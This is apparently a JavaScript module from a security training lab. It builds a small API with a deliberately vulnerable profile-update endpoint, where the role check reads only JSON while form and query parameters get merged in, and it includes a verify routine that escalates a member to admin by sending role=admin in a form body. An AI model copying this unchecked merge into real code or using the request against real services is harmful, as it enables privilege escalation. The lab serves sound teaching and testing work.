// Reference lab: the validator reads only a JSON body; the handler merges query string,
// urlencoded form and JSON. Vulnerable: role=admin in the query or a form body skips the
// check. Patched: the validator checks the merged parameters.
import { client, json, parseBody, serve, sessions } from './_kit.mjs';

export const meta = { playbook: 'content-type-param-source-confusion' };
const USERS = new Map([['ari', { password: 'ari-ref-2026' }]]);

export function start({ patched }) {
  const auth = sessions(USERS);
  const profiles = new Map([['ari', { username: 'ari', displayName: 'Ari', role: 'member' }]]);
  return serve((req, res, url, raw) => {
    const { ct, body } = parseBody(req, raw);
    if (req.method === 'GET' && url.pathname === '/api')
      return json(res, 200, { routes: ['POST /api/login', 'GET /api/me', 'PATCH /api/me {displayName}', 'GET /api/admin/users  (role admin)'] });
    if (req.method === 'POST' && url.pathname === '/api/login') {
      const token = auth.login(body);
      return token ? json(res, 200, { token }) : json(res, 401, { error: 'invalid credentials' });
    }
    const user = auth.user(req);
    if (!user) return json(res, 401, { error: 'login required' });
    const me = profiles.get(user.name);
    if (req.method === 'GET' && url.pathname === '/api/me') return json(res, 200, me);
    if (req.method === 'GET' && url.pathname === '/api/admin/users')
      return me.role === 'admin' ? json(res, 200, { users: ['ari', 'USERLIST-MARKER'] }) : json(res, 403, { error: 'admin only' });
    if (req.method === 'PATCH' && url.pathname === '/api/me') {
      const params = { ...Object.fromEntries(url.searchParams), ...(body ?? {}) };
      const checked = patched ? params : ct === 'application/json' ? (body ?? {}) : {};
      if ('role' in checked) return json(res, 403, { error: 'role cannot be changed' });
      for (const k of ['displayName', 'role']) if (typeof params[k] === 'string') me[k] = params[k];
      return json(res, 200, me);
    }
    return json(res, 404, { error: 'not found' });
  });
}

export async function verify(base) {
  const http = client(base);
  const token = (await http('POST', '/api/login', { body: { username: 'ari', password: 'ari-ref-2026' } })).json.token;
  await http('GET', '/api');
  const ctl = await http('PATCH', '/api/me', { token, body: { role: 'admin' } });
  // which formats does the endpoint accept? a form body with a harmless field
  const fmt = await http('PATCH', '/api/me', { token, headers: { 'content-type': 'application/x-www-form-urlencoded' }, body: 'displayName=Ari%20F' });
  const hit = await http('PATCH', '/api/me', { token, headers: { 'content-type': 'application/x-www-form-urlencoded' }, body: 'displayName=Ari&role=admin' });
  const admin = await http('GET', '/api/admin/users', { token });
  return {
    control: ctl.status === 403,
    controlEvidence: `JSON role → ${ctl.status}`,
    ok: admin.status === 200,
    evidence: `form displayName → ${fmt.status} (${fmt.json?.displayName}); form role=admin → ${hit.status}; admin route ${admin.status}`,
    steps: ['map-input-formats', 'baseline-filter', 'move-the-field', 'confirm-privilege'],
  };
}
